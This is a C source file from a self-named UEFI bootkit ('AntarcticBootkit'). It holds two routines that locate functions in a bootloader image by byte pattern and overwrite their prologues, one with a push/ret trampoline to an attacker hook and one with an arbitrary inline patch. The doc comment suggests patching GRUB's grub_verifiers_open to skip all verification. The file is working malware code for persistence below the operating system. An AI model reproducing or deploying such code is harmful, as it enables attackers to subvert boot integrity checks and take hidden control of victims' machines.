// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	@file

	Hooks Boot
**/



// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------
// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Uefi.h
// Root include file for Mde Package UEFI, UEFI_APPLICATION type modules. This is the include file for any module of type UEFI and UEFI_APPLICATION. Uefi modules only use types defined via this include file and can be ported easily to any environment.
#include <Uefi.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiBootServicesTableLib.h
// Provides a service to retrieve a pointer to the EFI Boot Services Table. Only available to DXE and UEFI module types.
#include <Library/UefiBootServicesTableLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiLib.h
// Provides library functions for common UEFI operations. Only available to DXE and UEFI module types. The UEFI Library provides functions and macros that simplify the development of UEFI Drivers and UEFI Applications. These functions and macros help manage EFI events, build simple locks utilizing EFI Task Priority Levels (TPLs), install EFI Driver Model related protocols, manage Unicode string tables for UEFI Drivers, and print messages on the console output and standard error devices.
#include <Library/UefiLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/BaseMemoryLib.h
// Provides copy memory, fill memory, zero memory, and GUID functions. The Base Memory Library provides optimized implementations for common memory-based operations. These functions should be used in place of coding your own loops to do equivalent common functions. This allows optimized library implementations to help increase performance.
#include <Library/BaseMemoryLib.h>



// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------
// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module0_PreBoot/Functions/Utils/Utils03Debug.h>
#include <Modules/Module1_Boot/Utils/Utils02Memory.h>
#include <Modules/Module1_Boot/Utils/Utils03Headers.h>
#include <Modules/Module1_Boot/Utils/Utils04Pattern.h>
#include <Modules/Module1_Boot/Utils/Utils05Address.h>
#include <Modules/Module1_Boot/Utils/Utils06Hooks.h>



// START -> STRUCTURES ------------------------------------------------------------------------------------------------------------------------
// START -> STRUCTURES ------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module1_Boot/Structures/Structures01PortableExecutable.h>



// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------
// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------



/**
	@brief          Apply a custom patch to a bootloader function.
	@details        This generic routine searches for a given byte pattern in the code section of a bootloader image, finds the start address of the function, saves its original bytes, and places a faux call template to redirect execution to a custom hook.


	@param[in]      ImageBase                   A pointer to the base address of the loaded image.
	@param[in]      ImageSize                   The size, in bytes, of the loaded image.
	@param[in]      Pattern                     A pointer to the pattern bytes to search.
	@param[in]      PatternSize                 The size of the pattern.
	@param[out]     OriginalPointer             A pointer to receive the located function address.
	@param[out]     BackupBytes                 A buffer to store backup of original function bytes.
	@param[in]      HookFunction                A pointer to the custom hook function.


	@retval         EFI_SUCCESS                 The patch was successfully applied.
	@retval         EFI_NOT_FOUND               The necessary functions were not found.
	@retval         other                       An error occurred during the patching process.
**/
EFI_STATUS
Boot_HooksBoot_PatchBootloader(
	IN              VOID                        *ImageBase,
	IN              UINTN                       ImageSize,
	IN              CONST UINT8                 *Pattern,
	IN              UINTN                       PatternSize,
	OUT             VOID                        **OriginalPointer,
	OUT             UINT8                       *BackupBytes,
	IN              VOID                        *HookFunction
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Hello\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	EFI_STATUS Status;


	// ---------------------------------------------------------------------------------------------------------------------
	// Get NT Headers
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Get NT Headers\r\n");

	CONST PEFI_IMAGE_NT_HEADERS NtHeaders = Boot_UtilsHeaders_GetNTHeadersPEFile(ImageBase, ImageSize);

	// Failed
	if (NtHeaders == NULL)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Boot_UtilsHeaders_GetNTHeadersPEFile failed.\r\n");
		return EFI_LOAD_ERROR;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Find code section
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Find code section\r\n");

	CONST PEFI_IMAGE_SECTION_HEADER CodeSection = IMAGE_FIRST_SECTION(NtHeaders);


	// ---------------------------------------------------------------------------------------------------------------------
	// Find pattern
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Find pattern\r\n");

	UINT8* Found = NULL;
	Status = Boot_UtilsPattern_FindPattern(Pattern, 0xCC, (UINT32)PatternSize, (UINT8*)((UINTN)ImageBase + (UINTN)CodeSection->VirtualAddress), (UINT32)CodeSection->SizeOfRawData, (VOID**)&Found);

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Boot_UtilsPattern_FindPattern failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Find function start
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Find function start\r\n");

	*OriginalPointer = (VOID*)Boot_UtilsAddress_FindStartAddressLinux(ImageBase, NtHeaders, Found);

	// Failed
	if (*OriginalPointer == NULL)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Could not resolve function start\r\n");
		return EFI_NOT_FOUND;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Raise TPL
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Raise TPL\r\n");

	// Raises task’s priority level and returns its previous value.
	EFI_TPL Tpl = gBS->RaiseTPL(TPL_HIGH_LEVEL);


	// ---------------------------------------------------------------------------------------------------------------------
	// Backup original bytes
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Backup original bytes\r\n");

	CopyMem(BackupBytes, *OriginalPointer, sizeof(Global_UtilsHooks_FauxCallHookTemplate));


	// ---------------------------------------------------------------------------------------------------------------------
	// Place faux call (push addr, ret)
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Write hook template\r\n");

	Boot_UtilsMemory_CopyMemory(*OriginalPointer, Global_UtilsHooks_FauxCallHookTemplate, sizeof(Global_UtilsHooks_FauxCallHookTemplate));


	// ---------------------------------------------------------------------------------------------------------------------
	// Insert hook address inside template
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Insert hook address inside template\r\n");

	Boot_UtilsMemory_CopyMemory((UINT8*)(*OriginalPointer) + Global_UtilsHooks_FauxCallHookTemplateAddressOffset, (UINTN*)&HookFunction, sizeof(UINTN));


	// ---------------------------------------------------------------------------------------------------------------------
	// Restore TPL
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Restore TPL\r\n");

	// Restore TPL to previous value
	gBS->RestoreTPL(Tpl);


	// ---------------------------------------------------------------------------------------------------------------------
	// Bye
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloader) - Bye\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return EFI_SUCCESS;
}



/**
	@brief          Apply an inline patch to a bootloader function.
	@details        This routine searches for a given byte pattern in the code section of a bootloader image, resolves the start address of the containing function, backs up its original bytes, and overwrites the prologue with a caller-supplied inline patch. Unlike Boot_HooksBoot_PatchBootloader, no hook function pointer is installed. Instead the function is patched in-place with a fixed byte sequence provided by the caller that alters its behaviour directly. This makes the routine fully generic, any inline patch can be applied to any bootloader function without modifying this code. Example usage: patching grub_verifiers_open with mov rax,rdi; ret so that the function always returns its first argument, satisfying the GRUB verifier contract without performing any actual verification.


	@param[in]      ImageBase                   A pointer to the base address of the loaded image.
	@param[in]      ImageSize                   The size, in bytes, of the loaded image.
	@param[in]      Pattern                     A pointer to the pattern bytes to search.
	@param[in]      PatternSize                 The size of the pattern.
	@param[out]     OriginalPointer             A pointer to receive the located function address.
	@param[out]     BackupBytes                 A buffer to store backup of original function bytes.
	@param[in]      InlinePatch                 A pointer to the byte sequence to write at the function prologue.
	@param[in]      InlinePatchSize             The size, in bytes, of the inline patch.


	@retval         EFI_SUCCESS                 The inline patch was successfully applied.
	@retval         EFI_NOT_FOUND               The necessary functions were not found.
	@retval         EFI_LOAD_ERROR              The NT headers of the image could not be parsed.
	@retval         other                       An error occurred during the patching process.
**/
EFI_STATUS
Boot_HooksBoot_PatchBootloaderInline(
	IN              VOID                        *ImageBase,
	IN              UINTN                       ImageSize,
	IN              CONST UINT8                 *Pattern,
	IN              UINTN                       PatternSize,
	OUT             VOID                        **OriginalPointer,
	OUT             UINT8                       *BackupBytes,
	IN              CONST UINT8                 *InlinePatch,
	IN              UINTN                       InlinePatchSize
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Hello\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	EFI_STATUS Status;


	// ---------------------------------------------------------------------------------------------------------------------
	// Get NT Headers
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Get NT Headers\r\n");

	CONST PEFI_IMAGE_NT_HEADERS NtHeaders = Boot_UtilsHeaders_GetNTHeadersPEFile(ImageBase, ImageSize);

	// Failed
	if (NtHeaders == NULL)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Boot_UtilsHeaders_GetNTHeadersPEFile failed.\r\n");
		return EFI_LOAD_ERROR;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Find code section
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Find code section\r\n");

	CONST PEFI_IMAGE_SECTION_HEADER CodeSection = IMAGE_FIRST_SECTION(NtHeaders);


	// ---------------------------------------------------------------------------------------------------------------------
	// Find pattern
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Find pattern\r\n");

	UINT8 *Found = NULL;
	Status = Boot_UtilsPattern_FindPattern(Pattern, 0xCC, (UINT32)PatternSize, (UINT8*)((UINTN)ImageBase + (UINTN)CodeSection->VirtualAddress), (UINT32)CodeSection->SizeOfRawData, (VOID**)&Found);

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Boot_UtilsPattern_FindPattern failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Find function start
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Find function start\r\n");

	*OriginalPointer = (VOID*)Boot_UtilsAddress_FindStartAddressLinux(ImageBase, NtHeaders, Found);

	// Failed
	if (*OriginalPointer == NULL)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Could not resolve function start\r\n");
		return EFI_NOT_FOUND;
	}

	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Function start resolved at %p\r\n", *OriginalPointer);


	// ---------------------------------------------------------------------------------------------------------------------
	// Raise TPL
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Raise TPL\r\n");

	// Raises task's priority level and returns its previous value.
	EFI_TPL Tpl = gBS->RaiseTPL(TPL_HIGH_LEVEL);


	// ---------------------------------------------------------------------------------------------------------------------
	// Backup original bytes
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Backup original bytes\r\n");

	Boot_UtilsMemory_CopyMemory(BackupBytes, *OriginalPointer, InlinePatchSize);


	// ---------------------------------------------------------------------------------------------------------------------
	// Write inline patch
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Write inline patch (%lu bytes at %p)\r\n", (UINT64)InlinePatchSize, *OriginalPointer);

	CopyMem(*OriginalPointer, InlinePatch, InlinePatchSize);


	// ---------------------------------------------------------------------------------------------------------------------
	// Restore TPL
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Restore TPL\r\n");

	// Restore TPL to previous value
	gBS->RestoreTPL(Tpl);


	// ---------------------------------------------------------------------------------------------------------------------
	// Bye
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/Boot.c] (PatchBootloaderInline) - Bye\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return EFI_SUCCESS;
}



// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------
